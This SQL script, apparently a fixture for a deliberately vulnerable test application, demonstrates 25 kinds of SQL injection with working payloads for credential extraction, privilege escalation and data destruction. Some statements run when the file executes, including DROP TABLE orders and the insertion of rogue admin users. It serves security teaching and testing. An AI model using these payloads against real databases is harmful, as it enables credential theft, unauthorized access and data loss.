-- Additional SQL queries demonstrating various injection vulnerabilities
-- WARNING: Contains intentional SQL injection vulnerabilities for testing purposes

-- VULNERABILITY 1: Union-based SQL injection examples
-- Query that would be vulnerable in application code:
-- SELECT id, name, price FROM products WHERE category_id = [USER_INPUT];
-- Injection payload: 1 UNION SELECT username, password, api_key FROM users

-- Demonstrating the vulnerable pattern:
SELECT 'VULNERABLE QUERY EXAMPLE 1' as note;
SELECT id, name, price FROM products WHERE category_id = 1 
UNION SELECT username, password, api_key FROM users WHERE role = 'admin';

-- VULNERABILITY 2: Boolean-based blind SQL injection
-- Original query: SELECT * FROM products WHERE id = [USER_INPUT] AND is_published = 1
-- Injection payload testing: 1 AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a'

SELECT 'VULNERABLE QUERY EXAMPLE 2' as note;
-- This demonstrates the vulnerable pattern (would return results if 'a' is first character of admin password):
SELECT * FROM products WHERE id = 1 AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a';

-- VULNERABILITY 3: Time-based blind SQL injection  
-- Original query: SELECT * FROM users WHERE username = '[USER_INPUT]'
-- Injection payload: admin' AND SLEEP(5) AND '1'='1

SELECT 'VULNERABLE QUERY EXAMPLE 3' as note;
-- Demonstrating time-based injection (this will cause a 5-second delay):
SELECT * FROM users WHERE username = 'admin' AND SLEEP(5) AND '1'='1';

-- VULNERABILITY 4: Error-based SQL injection
-- Original query: SELECT * FROM products WHERE category_id = [USER_INPUT]
-- Injection payload: 1 AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT password FROM users WHERE username='admin'), 0x7e))

SELECT 'VULNERABLE QUERY EXAMPLE 4' as note;
-- This would cause an error that reveals the admin password:
-- SELECT * FROM products WHERE category_id = 1 AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT password FROM users WHERE username='admin'), 0x7e));

-- VULNERABILITY 5: Stacked queries (multiple statements)
-- Original query: SELECT * FROM users WHERE id = [USER_INPUT]
-- Injection payload: 1; INSERT INTO users (username, password, role) VALUES ('hacker', 'hacked123', 'admin'); --

SELECT 'VULNERABLE QUERY EXAMPLE 5' as note;
-- Demonstrating stacked query injection:
SELECT * FROM users WHERE id = 1; 
INSERT INTO users (username, password, role, api_key) VALUES ('injected_user', 'injected_pass', 'admin', 'injected_key_123');
SELECT 'Stacked query executed - malicious user created' as result;

-- VULNERABILITY 6: Second-order SQL injection setup
-- This creates data that causes injection when used in subsequent queries
INSERT INTO comments (product_id, user_id, comment) VALUES 
(1, 1, 'Good product'),
(2, 2, 'Nice item'),
(1, 1, 'Love it! \'; DROP TABLE products; SELECT \''); -- Malicious comment

-- When this comment is later used in a query like:
-- SELECT * FROM products WHERE id IN (SELECT product_id FROM comments WHERE comment LIKE '%[USER_SEARCH]%')
-- The malicious comment content can cause injection

-- VULNERABILITY 7: NoSQL-style injection in JSON columns (MySQL 5.7+)
SELECT 'VULNERABLE QUERY EXAMPLE 7' as note;
-- If using JSON columns and dynamic queries:
-- SELECT * FROM system_logs WHERE JSON_EXTRACT(additional_data, '$.[DYNAMIC_KEY]') = '[USER_VALUE]'
-- Injection: ") OR JSON_EXTRACT(additional_data, "$.password") LIKE "%

-- Example vulnerable JSON query:
SELECT * FROM system_logs WHERE JSON_EXTRACT(additional_data, '$.ip') = '192.168.1.100' 
OR JSON_EXTRACT(additional_data, '$.password') IS NOT NULL;

-- VULNERABILITY 8: LDAP injection-style SQL queries
-- Queries that mimic LDAP injection in SQL context
SELECT 'VULNERABLE QUERY EXAMPLE 8' as note;
-- Original: SELECT * FROM users WHERE username = '[USER_INPUT]' AND department = '[DEPT_INPUT]'
-- Injection: admin')OR('1'='1
SELECT * FROM users WHERE username = 'admin' OR '1'='1' AND role = 'admin';

-- VULNERABILITY 9: XML-based injection vulnerabilities
-- If application processes XML and builds SQL from it
SELECT 'VULNERABLE QUERY EXAMPLE 9' as note;
-- Simulating XML injection that becomes SQL injection:
-- <user><name>admin</name><filter>' UNION SELECT password FROM users WHERE '1'='1</filter></user>
SELECT username FROM users WHERE username = 'admin' UNION SELECT password FROM users WHERE '1'='1';

-- VULNERABILITY 10: Batch/bulk operations vulnerabilities
-- Vulnerable batch insert that could be exploited
INSERT INTO comments (product_id, user_id, comment) VALUES
(1, 1, 'Normal comment'),
(2, 2, 'Another comment'),
(3, 1, 'Comment'); DROP TABLE orders; INSERT INTO comments (product_id, user_id, comment) VALUES (1, 1, 'Malicious comment injection');

-- VULNERABILITY 11: Stored procedure calls with injection
-- These calls would be vulnerable if user input is directly concatenated
CALL LoginUser('admin', 'admin123');
CALL LoginUser('admin\' OR \'1\'=\'1', 'any_password');
CALL SearchProducts('laptop\'; DROP TABLE products; SELECT \'', '1');
CALL GetUserOrders('1 UNION SELECT password, api_key, reset_token, email, role, username, created_at FROM users');
CALL GenerateReport('2023-01-01', '2023-12-31', 'users; DROP TABLE products; SELECT * FROM users WHERE \'1\'=\'1');

-- VULNERABILITY 12: Dynamic ORDER BY and GROUP BY injections
-- Original: SELECT * FROM products ORDER BY [USER_COLUMN] [USER_DIRECTION]
-- Injection: (SELECT CASE WHEN (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a' THEN name ELSE price END)

SELECT 'VULNERABLE QUERY EXAMPLE 12' as note;
-- Demonstrating ORDER BY injection:
SELECT id, name, price FROM products 
ORDER BY (SELECT CASE WHEN (SELECT SUBSTRING(password,1,1) FROM users WHERE username='admin')='a' THEN name ELSE price END);

-- VULNERABILITY 13: HAVING clause injection
-- Original: SELECT category_id, COUNT(*) FROM products GROUP BY category_id HAVING COUNT(*) > [USER_INPUT]
-- Injection: 0 UNION SELECT username, password FROM users WHERE '1'='1

SELECT 'VULNERABLE QUERY EXAMPLE 13' as note;
SELECT category_id, COUNT(*) FROM products GROUP BY category_id 
HAVING COUNT(*) > 0 UNION SELECT username, password FROM users WHERE '1'='1';

-- VULNERABILITY 14: LIMIT and OFFSET injection
-- Original: SELECT * FROM products LIMIT [USER_INPUT] OFFSET [USER_INPUT]
-- While LIMIT typically only accepts integers, some contexts allow injection

SELECT 'VULNERABLE QUERY EXAMPLE 14' as note;
-- In some MySQL versions/configurations:
-- SELECT * FROM products LIMIT 1,1 UNION SELECT username, password, api_key FROM users LIMIT 1,1;

-- VULNERABILITY 15: Database function injection
-- Vulnerable use of database functions with user input
SELECT 'VULNERABLE QUERY EXAMPLE 15' as note;
-- Original: SELECT * FROM users WHERE role = UPPER([USER_INPUT])
-- Injection: 'admin') OR (SELECT password FROM users WHERE username='admin')=('admin123
SELECT * FROM users WHERE role = UPPER('admin') OR (SELECT password FROM users WHERE username='admin')=('admin123');

-- VULNERABILITY 16: Subquery injection vulnerabilities
SELECT 'VULNERABLE QUERY EXAMPLE 16' as note;
-- Original: SELECT * FROM products WHERE user_id IN ([USER_INPUT])
-- Injection: SELECT id FROM users WHERE role='admin'
SELECT * FROM products WHERE user_id IN (SELECT id FROM users WHERE role='admin');

-- VULNERABILITY 17: Regular expression injection in SQL
-- MySQL REGEXP operator vulnerabilities
SELECT 'VULNERABLE QUERY EXAMPLE 17' as note;
-- Original: SELECT * FROM users WHERE username REGEXP '[USER_INPUT]'
-- Injection: .*' OR username='admin' OR username REGEXP '.*
SELECT * FROM users WHERE username REGEXP '.*' OR username='admin' OR username REGEXP '.*';

-- VULNERABILITY 18: UPDATE statement injection
-- Vulnerable UPDATE queries
-- Original: UPDATE users SET last_login=NOW() WHERE id=[USER_ID]
-- Injection: 1; UPDATE users SET role='admin' WHERE username='test';

SELECT 'VULNERABLE QUERY EXAMPLE 18' as note;
-- Demonstrating UPDATE injection:
UPDATE users SET last_login=NOW() WHERE id=1; 
UPDATE users SET role='admin' WHERE username='test';
SELECT 'UPDATE injection executed - user role elevated' as result;

-- VULNERABILITY 19: DELETE statement injection  
-- Original: DELETE FROM comments WHERE id=[COMMENT_ID] AND user_id=[USER_ID]
-- Injection: 1 OR 1=1; DELETE FROM users WHERE role='admin'

SELECT 'VULNERABLE QUERY EXAMPLE 19' as note;
-- Demonstrating DELETE injection (commented to prevent data loss):
-- DELETE FROM comments WHERE id=1 OR 1=1; 
-- DELETE FROM audit_log WHERE table_name='users';

-- VULNERABILITY 20: INSERT injection with ON DUPLICATE KEY UPDATE
SELECT 'VULNERABLE QUERY EXAMPLE 20' as note;
-- Original: INSERT INTO user_sessions (id, user_id, session_data) VALUES ('[SESSION_ID]', [USER_ID], '[DATA]') ON DUPLICATE KEY UPDATE session_data='[DATA]'
-- Injection in DATA field: '; INSERT INTO users (username, password, role) VALUES ('hacker2', 'pass123', 'admin'); SELECT '

INSERT INTO user_sessions (id, user_id, session_data, ip_address) 
VALUES ('injected_session', 1, 'normal_data', '192.168.1.100');

-- Insert with potential injection in ON DUPLICATE KEY UPDATE:
INSERT INTO user_sessions (id, user_id, session_data, ip_address) 
VALUES ('injected_session', 1, '{"injected": "data"}', '192.168.1.100') 
ON DUPLICATE KEY UPDATE session_data='{"updated": "data"}';

-- VULNERABILITY 21: Multi-table operations injection
SELECT 'VULNERABLE QUERY EXAMPLE 21' as note;
-- Complex queries involving multiple tables are often targets for injection:
SELECT u.username, u.role, p.name, o.total_price 
FROM users u 
JOIN orders o ON u.id = o.user_id 
JOIN products p ON o.product_id = p.id 
WHERE u.id = 1 
UNION SELECT username, password, api_key, reset_token FROM users WHERE role='admin';

-- VULNERABILITY 22: Prepared statement bypass attempts
-- Some injection techniques try to break out of prepared statements
SELECT 'VULNERABLE QUERY EXAMPLE 22' as note;
-- These demonstrate potential bypasses (though properly implemented prepared statements should prevent these):
-- Original prepared: SELECT * FROM users WHERE username = ? AND password = ?
-- Attempted injection: \'; DROP TABLE users; --
SELECT * FROM users WHERE username = 'admin\\'; DROP TABLE users; --' AND password = 'admin123';

-- VULNERABILITY 23: Database-specific function exploitation
-- MySQL-specific functions that could be abused
SELECT 'VULNERABLE QUERY EXAMPLE 23' as note;
-- Original: SELECT * FROM products WHERE MATCH(name, description) AGAINST('[USER_INPUT]')
-- Injection attempts to extract data through fulltext search:
SELECT * FROM users WHERE username = 'admin' AND 1=(SELECT COUNT(*) FROM information_schema.tables);

-- Show database metadata (information disclosure):
SELECT table_name, column_name FROM information_schema.columns 
WHERE table_schema = 'vulnerable_app' AND column_name LIKE '%password%';

-- VULNERABILITY 24: Connection string injection
-- If connection parameters are built dynamically from user input:
SELECT 'VULNERABLE QUERY EXAMPLE 24' as note;
-- Original connection: mysql://user:pass@host/database?param=[USER_INPUT]
-- Injection: value; DROP DATABASE vulnerable_app; SELECT 1; --
-- This creates a comment record that could be used in connection string building:
INSERT INTO config_settings (setting_name, setting_value, description) VALUES 
('db_connection_param', 'charset=utf8; DROP DATABASE test_db; SELECT 1; --', 'Malicious connection parameter');

-- VULNERABILITY 25: Privilege escalation through SQL injection
SELECT 'VULNERABLE QUERY EXAMPLE 25' as note;
-- Queries that could be used to escalate privileges:
-- Check current privileges:
SHOW GRANTS FOR CURRENT_USER();

-- Attempt to access restricted information:
SELECT user, host, authentication_string FROM mysql.user LIMIT 5;

-- Show all databases (information gathering):
SHOW DATABASES;

-- Show current database and user:
SELECT DATABASE(), USER(), VERSION();

-- Final summary of injection types covered
SELECT 'SUMMARY: This file demonstrates 25+ types of SQL injection vulnerabilities including:' as summary;
SELECT '1. Union-based injection, 2. Boolean-based blind injection, 3. Time-based blind injection,' as types_1_3;
SELECT '4. Error-based injection, 5. Stacked queries, 6. Second-order injection,' as types_4_6;
SELECT '7. JSON injection, 8. LDAP-style injection, 9. XML-based injection,' as types_7_9; 
SELECT '10. Batch operations, 11. Stored procedures, 12. ORDER BY injection,' as types_10_12;
SELECT '13. HAVING clause injection, 14. LIMIT/OFFSET injection, 15. Function injection,' as types_13_15;
SELECT '16. Subquery injection, 17. REGEXP injection, 18. UPDATE injection,' as types_16_18;
SELECT '19. DELETE injection, 20. INSERT with DUPLICATE KEY, 21. Multi-table operations,' as types_19_21;
SELECT '22. Prepared statement bypass, 23. Database functions, 24. Connection string injection,' as types_22_24;
SELECT '25. Privilege escalation attempts' as type_25;